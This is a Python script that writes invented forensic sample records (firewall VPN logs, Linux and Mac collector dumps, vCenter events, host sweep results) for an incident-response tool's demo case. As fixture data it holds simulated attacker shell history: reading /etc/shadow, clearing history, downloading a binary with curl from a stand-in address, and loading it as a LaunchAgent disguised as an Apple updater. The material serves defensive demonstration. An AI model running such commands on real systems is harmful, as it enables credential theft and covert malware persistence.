"""Write samples/: made-up VPN, Linux, Mac, vCenter and engagement records that go beside the tool's own sample case
(IR-2026-045), so the demo shows the screens that read them. The line forms are those the tool's tests use; names are
invented and addresses are documentation space. They agree with the case: the intrusion begins with a download on WEB-01,
not at the VPN, and the server that is used against the virtual machines is DB-02, after it was taken over.
"""
import base64, csv, hashlib, io, json, plistlib, re, shutil, sqlite3, tempfile
from datetime import datetime
from pathlib import Path

OUT = Path(__file__).resolve().parent / "samples"
D, DB02, WEB01 = "2026-05-02T", "192.0.2.12", "192.0.2.11"

def vpn():
    def asa(ts, msg, pri=6): return f"<166>{ts} fw-01 : %ASA-{pri}-{msg}"
    def session(user, ip, inside, a, b, took):
        return [(a, asa(a, f"113039: Group <GP_ALL> User <{user}> IP <{ip}> AnyConnect parent session started.")),
                (a, asa(a[:-2] + "2Z", f"722051: Group <GP_ALL> User <{user}> IP <{ip}> IPv4 Address <{inside}> IPv6 address <::> assigned to session")),
                (b, asa(b, f"113019: Group = GP_ALL, Username = {user}, IP = {ip}, Session disconnected. Session Type: SSL, Duration: {took}, Bytes xmt: 18874368, Bytes rcv: 4194304, Reason: User Requested", 4))]
    rows = session("asmith", "198.51.100.23", "192.0.2.201", D + "07:42:00Z", D + "11:58:00Z", "4h:16m:00s")
    rows += session("bchen", "198.51.100.64", "192.0.2.202", D + "08:05:00Z", D + "09:20:00Z", "1h:15m:00s")
    return "\n".join(x for _, x in sorted(rows, key=lambda r: r[0])) + "\n"

def linux():
    def iso(t, msg, proc="sshd[812]"): return f"{D}{t}.123456+00:00 app-01 {proc}: {msg}"
    return {
        "var/log/auth.log": "\n".join([
            iso("07:55:10", "Accepted publickey for deploy from 192.0.2.50 port 50212 ssh2: ED25519 SHA256:cXAovSPs4B9KEWwi7AE7k51NI3E0FGUNxO/DwyySxus"),
            iso("09:56:02", f"Failed password for root from {DB02} port 58310 ssh2"),
            iso("09:56:09", f"Failed password for root from {DB02} port 58310 ssh2"),
            iso("09:56:31", f"Accepted password for deploy from {DB02} port 58322 ssh2"),
            iso("09:57:04", "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash", "sudo[2214]")]) + "\n",
        "home/deploy/.bash_history": "\n".join(["#1777708560", "systemctl status nginx", "#1777715840", "cat /etc/shadow", "#1777715895",
            "tar czf /tmp/site.tgz /srv/app/config", "#1777715950", "ssh deploy@192.0.2.50", "#1777716250", "history -c"]) + "\n",
        "etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        "etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndeploy:x:1000:1000::/home/deploy:/bin/bash\n",
        "etc/timezone": "Etc/UTC\n"}

def app01():
    """The same Linux server as AFA's own collector brings it: what was running at that moment, then the files."""
    def process(pid, parent, exe, cmd, name, sockets="", began=100):
        return f"P {pid}\nstat {pid} ({name}) S {parent} " + "0 " * 17 + f"{began} 0 0\nexe {exe}\ncmd {cmd}\nuid {33 if pid == 703 else 0}\n" + "".join(f"sockets {s}\n" for s in sockets.split())
    host = "at 2026-05-02T10:41:12Z\nnow 1777718472\nuid 0\nself 2391\ndays 30\nsystem Linux 6.1.0-28-amd64 x86_64\nticks 100\nuptime 864000.00 1\nrelease \"Debian GNU/Linux 12 (bookworm)\""
    running = "".join([process(1, 0, "/usr/lib/systemd/systemd", "/sbin/init", "systemd"), process(640, 1, "/usr/sbin/sshd", "sshd: /usr/sbin/sshd -D", "sshd", "8101", 900),
                       process(702, 1, "/usr/sbin/nginx", "nginx: master process /usr/sbin/nginx", "nginx", "8120", 950), process(703, 702, "/usr/sbin/nginx", "nginx: worker process", "nginx", "8120 8131", 951),
                       process(2198, 640, "/usr/sbin/sshd", "sshd: deploy@pts/1", "sshd", "9044", 86131900), process(2201, 2198, "/usr/bin/bash", "-bash", "bash", "", 86132000)])
    def link(n, here, there, state, inode): return f"  {n}: {here} {there} {state} 00000000:00000000 00:00000000 00000000     0        0 {inode} 1"
    tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" + "\n".join([      # addresses are written backwards there: 150200C0 is 192.0.2.21
        link(0, "00000000:0016", "00000000:0000", "0A", 8101), link(1, "00000000:01BB", "00000000:0000", "0A", 8120), link(2, "150200C0:0016", "0C0200C0:E3D2", "01", 9044), link(3, "150200C0:9A10", "0D0200C0:0185", "01", 8131)])
    head = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops"
    modules = "nf_tables 311296 3 - Live 0x0000000000000000\next4 1130496 1 - Live 0x0000000000000000\nvirtio_net 86016 0 - Live 0x0000000000000000"
    journal = "\n".join(re.sub(r"\.\d+\+00:00", "+00:00", x) for x in linux()["var/log/auth.log"].splitlines())
    given = [("live:host", host), ("live:processes", running), ("live:tcp", tcp), ("live:udp", head), ("live:modules", modules), ("live:sysmodules", "ext4\nnf_tables\nvirtio_net"), ("live:journal", journal),
             ("live:suid", "/usr/bin/mount\n/usr/bin/passwd\n/usr/bin/su\n/usr/bin/sudo"), *(("file:/" + n, text) for n, text in linux().items()), ("file:/etc/hostname", "app-01\n"), ("live:end", "older_logs 0")]
    return "AFA-LINUX 1 1.1.0\n" + "".join(f"S text {n}\n" + "".join(f"|{x}\n" for x in text.splitlines()) + "E read \n" for n, text in given) + f"Z {len(given)}\n"

def _table(create, into, rows):
    """The bytes of a list as macOS keeps it (SQLite)."""
    with tempfile.TemporaryDirectory() as t:
        db = sqlite3.connect(Path(t) / "x.db")
        db.execute(create)
        db.executemany(into, rows)
        db.commit()
        db.close()
        return (Path(t) / "x.db").read_bytes()


def mac01():
    """The Mac that the operations team works on, as AFA's own collector for Macs brings it. In the morning its owner went from it to the
    Linux server. Two hours later somebody came back the same way with the same password, and left a program there that calls itself Apple's."""
    at = lambda t: int(datetime.fromisoformat(D + t + "+00:00").timestamp())                    # noqa: E731
    owner, drop = "/Users/deploy", "/Users/Shared/.cache/updated"
    notes = "/Applications/Field Notes.app/Contents/MacOS/Field Notes"
    entry, redis = f"{owner}/Library/LaunchAgents/com.apple.softwareupdate.check.plist", "/opt/homebrew/opt/redis/bin/redis-server"
    host = "\n".join([f"at {D}10:52:30Z", f"now {at('10:52:30')}", "uid 0", "self 5120", "days 30", "system Darwin 25.6.0 arm64", "release macOS 26.7.3 (25G342)", f"boot {at('05:48:10')}",
                      "sip System Integrity Protection status: enabled.", "gatekeeper assessments enabled", "fulldisk yes"])
    procs = [(1, 0, 0, "05:48:10", "/sbin/launchd", ""), (152, 1, 0, "05:48:21", "/usr/libexec/logd", ""), (388, 1, 88, "05:48:33", "/System/Library/PrivateFrameworks/SkyLight.framework/Versions/A/Resources/WindowServer", " -daemon"),
             (611, 1, 501, "05:49:02", redis, " 127.0.0.1:6379"), (702, 1, 501, "05:51:40", "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", ""), (733, 702, 501, "05:51:44", "/bin/zsh", " -l"),
             (801, 1, 501, "06:10:12", notes, ""), (4391, 1, 0, "09:59:58", "/usr/libexec/sshd-session", " -R"), (4410, 1, 501, "10:01:35", drop, " -q")]
    programs = "\n".join(f"{pid:5} {up:5} {uid:5} Sat May  2 {t} 2026     {exe}{more}" for pid, up, uid, t, exe, more in procs)
    files = "\n".join(f"p{pid}\nftxt\nn{exe}\nftxt\nn/usr/lib/dyld" for pid, _, _, _, exe, _ in procs)
    sockets = "\n".join([f"p1\nclaunchd\nu0\nf12\ntIPv4\nPTCP\nn*:22\nTST=LISTEN", "p611\ncredis-server\nu501\nf6\ntIPv4\nPTCP\nn127.0.0.1:6379\nTST=LISTEN",
                         "p4410\ncupdated\nu501\nf5\ntIPv4\nPTCP\nn192.0.2.50:52144->203.0.113.45:443\nTST=ESTABLISHED"])
    signed = "\n".join([f"program {drop}", "Identifier=updated-5555494427", "Signature=adhoc", "holds no", f"program {redis}", "Identifier=redis-server", "Signature=adhoc", "holds no", f"program {notes}", "Identifier=test.example.fieldnotes",
                        "Authority=Developer ID Application: Example Notes (ABCDE12345)", "Authority=Developer ID Certification Authority", "Authority=Apple Root CA", "holds developer", "mark=0083;" + format(at("06:09:20"), "x") + ";Safari;0B5E7C1A-3C52-4E0A-9B51-0D7F6C1E2A33",
                        "from=" + plistlib.dumps(["https://downloads.example.test/FieldNotes.dmg", "https://notes.example.test/"], fmt=plistlib.FMT_BINARY).hex()])
    profile = "\n".join(["level _computerlevel", "profile", "ProfileDisplayName Company management", "ProfileIdentifier test.example.management", "ProfileInstallDate 2026-01-12 09:14:05 +0000", "ProfileOrganization Example Corp (made up)", "ProfileRemovalDisallowed true",
                         "ProfileType Configuration", "ProfileVerificationState verified", "payload", "PayloadType com.apple.mdm", "payload", "PayloadType com.apple.mobiledevice.passwordpolicy", "payload", "PayloadType com.apple.security.firewall", "done"])
    downloads = _table("""CREATE TABLE LSQuarantineEvent (LSQuarantineEventIdentifier TEXT PRIMARY KEY NOT NULL, LSQuarantineTimeStamp REAL, LSQuarantineAgentBundleIdentifier TEXT, LSQuarantineAgentName TEXT, LSQuarantineDataURLString TEXT,
      LSQuarantineSenderName TEXT, LSQuarantineSenderAddress TEXT, LSQuarantineTypeNumber INTEGER, LSQuarantineOriginTitle TEXT, LSQuarantineOriginURLString TEXT, LSQuarantineOriginAlias BLOB)""",
                       "INSERT INTO LSQuarantineEvent (LSQuarantineEventIdentifier, LSQuarantineTimeStamp, LSQuarantineAgentBundleIdentifier, LSQuarantineAgentName, LSQuarantineDataURLString, LSQuarantineOriginURLString) VALUES (?,?,'com.apple.Safari','Safari',?,?)",
                       [("1", at("06:09:20") - 978307200, "https://downloads.example.test/FieldNotes.dmg", "https://notes.example.test/"), ("2", at("06:31:44") - 978307200, "https://intranet.corp.example/files/oncall-may.pdf", "https://intranet.corp.example/")])
    permissions = _table("""CREATE TABLE access (service TEXT NOT NULL, client TEXT NOT NULL, client_type INTEGER NOT NULL, auth_value INTEGER NOT NULL, auth_reason INTEGER NOT NULL, auth_version INTEGER NOT NULL, csreq BLOB, policy_id INTEGER,
      indirect_object_identifier_type INTEGER, indirect_object_identifier TEXT NOT NULL DEFAULT 'UNUSED', indirect_object_code_identity BLOB, flags INTEGER, last_modified INTEGER NOT NULL DEFAULT 0)""",
                         "INSERT INTO access (service, client, client_type, auth_value, auth_reason, auth_version, last_modified) VALUES (?,?,?,?,?,1,?)",
                         [("kTCCServiceSystemPolicyAllFiles", "com.apple.Terminal", 0, 2, 3, at("00:00:00") - 80 * 86400), ("kTCCServiceSystemPolicyAllFiles", drop, 1, 0, 5, at("10:02:10")), ("kTCCServiceScreenCapture", drop, 1, 0, 5, at("10:02:11"))])
    coded = lambda data: "\n".join(re.findall(".{1,1000}", base64.b64encode(data).decode()))          # noqa: E731

    accounts = "\n".join(["account root", "uid 0", "home /var/root", "shell /bin/sh", "hidden ", "account deploy", "uid 501", f"home {owner}", "shell /bin/zsh", "hidden ", "creationTime 1738310400", "admins root deploy"])
    said = lambda t, text: json.dumps({"timezoneName": "", "messageType": "Info", "eventType": "logEvent", "userID": 0, "processImagePath": "/usr/libexec/sshd-session", "processID": 4391, "timestamp": f"2026-05-02 {t}.204113+0000", "eventMessage": text})           # noqa: E731
    log = "\n".join([said("09:59:12", "Failed password for deploy from 192.0.2.21 port 40108 ssh2"), said("09:59:58", "Accepted password for deploy from 192.0.2.21 port 40112 ssh2"), '{"count":2,"finished":1}'])
    history = "\n".join(f": {at(t)}:0;{c}" for t, c in (("06:02:11", "brew services list"), ("07:55:02", "ssh deploy@app-01"), ("10:00:48", "mkdir -p /Users/Shared/.cache"), ("10:01:05", f"curl -s http://203.0.113.45/m -o {drop}"),
                                                          ("10:01:12", f"chmod +x {drop}"), ("10:01:33", f"launchctl load {entry}")))
    job = lambda label, *words: plistlib.dumps({"Label": label, "ProgramArguments": list(words), "RunAtLoad": True, "KeepAlive": True}).decode()           # noqa: E731
    given = [("live:host", host), ("live:programs", programs), ("live:files", files), ("live:sockets", sockets), ("live:kexts", ""), ("live:sysext", "0 extension(s)"), ("live:who", "deploy   console      May  2 05:49"), ("live:signatures", signed),
             ("live:accounts", accounts), ("live:last", "deploy     ttys001                    Sat May  2 2026 05:51   still logged in\ndeploy     console                    Sat May  2 2026 05:49   still logged in"), ("live:background", ""),
             ("file:/etc/timezone", "Etc/UTC"), ("file:/etc/hostname", "mac-01"), ("live:unified", log), ("live:kept", str(at("00:00:00") - 40 * 86400)), ("file:/Library/LaunchDaemons/homebrew.mxcl.redis.plist", job("homebrew.mxcl.redis", redis, "127.0.0.1:6379")),
             ("live:hooks", ""), ("live:suid", ""), ("live:profiles", profile), ("live:receipts", "com.apple.pkg.CLTools_Executables\ntest.example.management.agent"), ("live:also", "downloads\npermissions"),
             (f"file:{owner}/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2", downloads), ("file:/Library/Application Support/com.apple.TCC/TCC.db", permissions), (f"file:{entry}", job("com.apple.softwareupdate.check", drop, "-q")), (f"file:{owner}/.zsh_history", history), ("live:end", "older_logs 0")]
    return "AFA-MACOS 1 1.1.0\n" + "".join(f"S {'text' if isinstance(d, str) else 'base64'} {n}\n" + "".join(f"|{x}\n" for x in (d if isinstance(d, str) else coded(d)).splitlines()) + "E read \n" for n, d in given) + f"Z {len(given)}\n"

def vcenter():
    def sso(ts, user, ip, kind, code):
        said = "logged in" if kind == "LoginSuccess" else "failed to log in"
        return f"{ts} " + json.dumps({"user": user, "client": ip, "timestamp": "", "description": f"User {user} {said} with response code {code}", "eventSeverity": "INFO", "type": f"com.vmware.sso.{kind}"})
    adm = "administrator@vsphere.local"
    log = "\n".join([sso(D + "07:20:11.204Z", adm, "192.0.2.50", "LoginSuccess", 200), sso(D + "10:08:02.310Z", adm, DB02, "LoginFailure", 401),
                     sso(D + "10:08:40.123Z", adm, DB02, "LoginSuccess", 200)]) + "\n"
    cols = ["Time", "Type", "UserName", "IpAddress", "UserAgent", "Vm", "Host", "Key", "FullFormattedMessage"]
    rows = [{"Time": D + "10:08:41.0000000Z", "Type": "UserLoginSessionEvent", "IpAddress": DB02, "UserAgent": "VMware-client/8.0.2", "FullFormattedMessage": f"User VSPHERE.LOCAL\\Administrator@{DB02} logged in as VMware-client/8.0.2"},
            {"Time": D + "10:09:20.0000000Z", "Type": "esx.audit.ssh.enabled", "Host": "esx-02", "FullFormattedMessage": "SSH access has been enabled."}]
    rows += [{"Time": f"{D}10:{10 + i // 3}:{(i % 3) * 20:02}.0000000Z", "Type": "VmPoweredOffEvent", "Vm": f"app-vm-{i + 1:02}", "Host": "esx-02", "FullFormattedMessage": f"app-vm-{i + 1:02} on esx-02 in DC is powered off"} for i in range(8)]
    out = io.StringIO()
    w = csv.DictWriter(out, cols, quoting=csv.QUOTE_ALL, lineterminator="\n")
    w.writeheader()
    w.writerows({**dict.fromkeys(cols, ""), "UserName": "VSPHERE.LOCAL\\Administrator", "Key": 4100 + n, **r} for n, r in enumerate(rows))
    return log, out.getvalue()

def light_checks(out):
    """What a sweep of twelve machines brought back: one has traces of the intruder, two did not answer."""
    end = D + "12:40:00Z"
    iocs = [{"value": v, "type": t} for v, t in (("203.0.113.45", "ipv4"), ("203.0.113.77", "ipv4"), ("svc_backup2", "account"), ("cdn.example-update.test", "domain"))]
    hosts = [f"{n}.corp.example" for n in ("app-02", "app-03", "dhcp-01", "file-01", "fs-03", "hr-01", "mail-01", "print-01", "sql-04", "web-02")]
    lost = [{"target": "old-erp.corp.example", "reason": "WinRM did not answer"}, {"target": "lab-07.corp.example", "reason": "Access is denied"}]
    for n, target in enumerate(hosts):
        name = target.split(".")[0].upper()
        rows = [("running processes", 74), ("network connections", 41), ("DNS cache", 60), ("services", 212), ("scheduled tasks", 131), ("Security 4624", 1800), ("System 7045", 3)]
        hits = [{"value": "svc_backup2", "type": "account", "source": "Security 4624", "matched": "user", "ts": D + "10:02:11Z", "record_id": "90311", "row": {"user": "CORP\\svc_backup2", "logon_type": "3", "src_ip": "192.0.2.13"}},
                {"value": "203.0.113.45", "type": "ipv4", "source": "network connections", "matched": "remote", "ts": "", "record_id": "", "row": {"process": "svchost.exe", "remote": "203.0.113.45:443", "state": "Established"}}] if name == "FS-03" else []
        data = json.dumps({"host": {"computer": name, "domain": "corp.example", "ips": [f"192.0.2.{60 + n}"]}, "days": 7, "finished_at": end, "indicators": iocs, "hits": hits, "hit_counts": [{"source": h["source"], "value": h["value"], "count": 1} for h in hits],
                           "own_logons_set_aside": 1, "sources": [{"source": s, "location": "", "state": "read", "count": c, "detail": "", "back_to": ""} for s, c in rows]}, indent=1).encode()
        d = out / f"check-{name.lower()}"
        d.mkdir(parents=True)
        (d / "sweep.json").write_bytes(data)
        (d / "manifest.json").write_text(json.dumps({"kind": "light check", "target": target, "collected_at": end, "files": [{"name": "sweep.json", "sha256": hashlib.sha256(data).hexdigest().upper()}]}, indent=1))
    (out / "sweep-summary-1.json").write_text(json.dumps({"started_at": D + "12:31:00Z", "finished_at": end, "asked": hosts + [x["target"] for x in lost], "not_reached": lost}, indent=1))

def main():
    shutil.rmtree(OUT, ignore_errors=True)
    (OUT / "vcenter/vc-01").mkdir(parents=True); (OUT / "vpn").mkdir(); (OUT / "linux").mkdir(); (OUT / "macs").mkdir()
    light_checks(OUT / "checks")
    (OUT / "vpn/fw-01.log").write_text(vpn(), encoding="utf-8")
    (OUT / "linux/app-01.afa").write_text(app01(), encoding="utf-8", newline="\n")
    (OUT / "macs/mac-01.afa").write_text(mac01(), encoding="utf-8", newline="\n")
    log, events = vcenter()
    (OUT / "vcenter/vc-01/audit_events.log").write_text(log, encoding="utf-8")
    (OUT / "vcenter/vc-01/events.csv").write_text(events, encoding="utf-8")

if __name__ == "__main__":
    main()
